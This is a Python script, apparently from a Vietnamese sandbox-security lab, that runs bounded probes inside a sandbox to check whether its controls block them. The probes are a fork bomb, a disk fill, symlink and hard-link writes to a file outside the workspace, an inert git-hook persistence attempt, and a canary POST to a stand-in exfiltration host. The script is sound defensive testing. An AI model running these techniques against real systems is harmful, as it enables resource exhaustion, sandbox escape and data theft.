"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import json
import os
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def record(probe: str, result: str, **details) -> str:
    """Diagnostics go to stderr; stdout stays compatible with asr.py."""
    print(json.dumps({"probe": probe, "result": result, **details}, ensure_ascii=False),
          file=sys.stderr, flush=True)
    return result


def failure(probe: str, exc: OSError, expected: tuple[int, ...], **details) -> str:
    result = "blocked" if exc.errno in expected else f"error: {exc}"
    return record(probe, result, errno=exc.errno,
                  errno_name=errno.errorcode.get(exc.errno, "UNKNOWN"),
                  exception=type(exc).__name__, message=str(exc), **details)


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return record("fork_bomb", "LEAKED", created=len(procs), limit=n)
    except OSError as exc:
        return failure("fork_bomb", exc, (errno.EAGAIN,), created=len(procs), limit=n)
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        try:
            with tempfile.NamedTemporaryFile(prefix=".d24_write_test_", dir=d) as f:
                f.write(b"x")
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.lexists(path)
    if existed:
        return record("disk_fill", "error: fixture already exists", path=path)
    created = False
    try:
        with open(path, "xb") as f:
            created = True
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return record("disk_fill", "LEAKED", path=path, bytes_written=mb << 20)
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return failure("disk_fill", e, (errno.ENOSPC, errno.EDQUOT, errno.EFBIG), path=path)
        return failure("disk_fill", e, (), path=path)
    finally:
        if created and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    name = "hard_link" if make_link is os.link else "symlink_traversal"
    created = False
    stage = "create_link"
    try:
        if not os.path.isfile(OUTSIDE):
            return record(name, "error: missing outside fixture", outside=OUTSIDE)
        make_link(OUTSIDE, link)
        created = True
        stage = "write_target"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return record(name, "LEAKED", outside=OUTSIDE, stage=stage)
    except OSError as exc:
        return failure(name, exc, (errno.EPERM, errno.EACCES, errno.EROFS), stage=stage,
                       outside=OUTSIDE, link=link)
    finally:
        if created and os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        with urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3) as response:
            return record("exfiltration", "LEAKED", http_status=response.status, url=EXFIL_URL)
    except urllib.error.HTTPError as exc:
        return record("exfiltration", "blocked" if exc.code == 403 else f"error: HTTP {exc.code}",
                      http_status=exc.code, message=str(exc), url=EXFIL_URL)
    except OSError as exc:
        reason = getattr(exc, "reason", exc)
        if isinstance(reason, OSError):
            return failure("exfiltration", reason, (errno.ENETUNREACH, errno.EHOSTUNREACH), url=EXFIL_URL)
        return record("exfiltration", f"error: {exc}", message=str(exc), url=EXFIL_URL)


def git_hook_probe() -> str:
    """Bounded persistence attempt: write an inert hook in an isolated fake repository.

    The fixture must exist before execution. Never writes into the real repository's
    .git directory, never runs a hook, and never overwrites an existing file.
    Only filesystem permission failures count as a block, not ENOENT/EXDEV.
    """
    hook_dir = os.path.join(WORKSPACE, "hook-fixture", ".git", "hooks")
    hook = os.path.join(hook_dir, "post-commit")
    created = False
    if not os.path.isdir(hook_dir):
        return record("git_hook_persistence", "error: missing hook fixture", path=hook_dir)
    try:
        with open(hook, "x", encoding="utf-8") as output:
            created = True
            output.write("#!/bin/sh\n# inert lab fixture; never executed\nexit 0\n")
        return record("git_hook_persistence", "LEAKED", path=hook)
    except OSError as exc:
        return failure("git_hook_persistence", exc, (errno.EPERM, errno.EACCES, errno.EROFS), path=hook)
    finally:
        if created:
            os.unlink(hook)
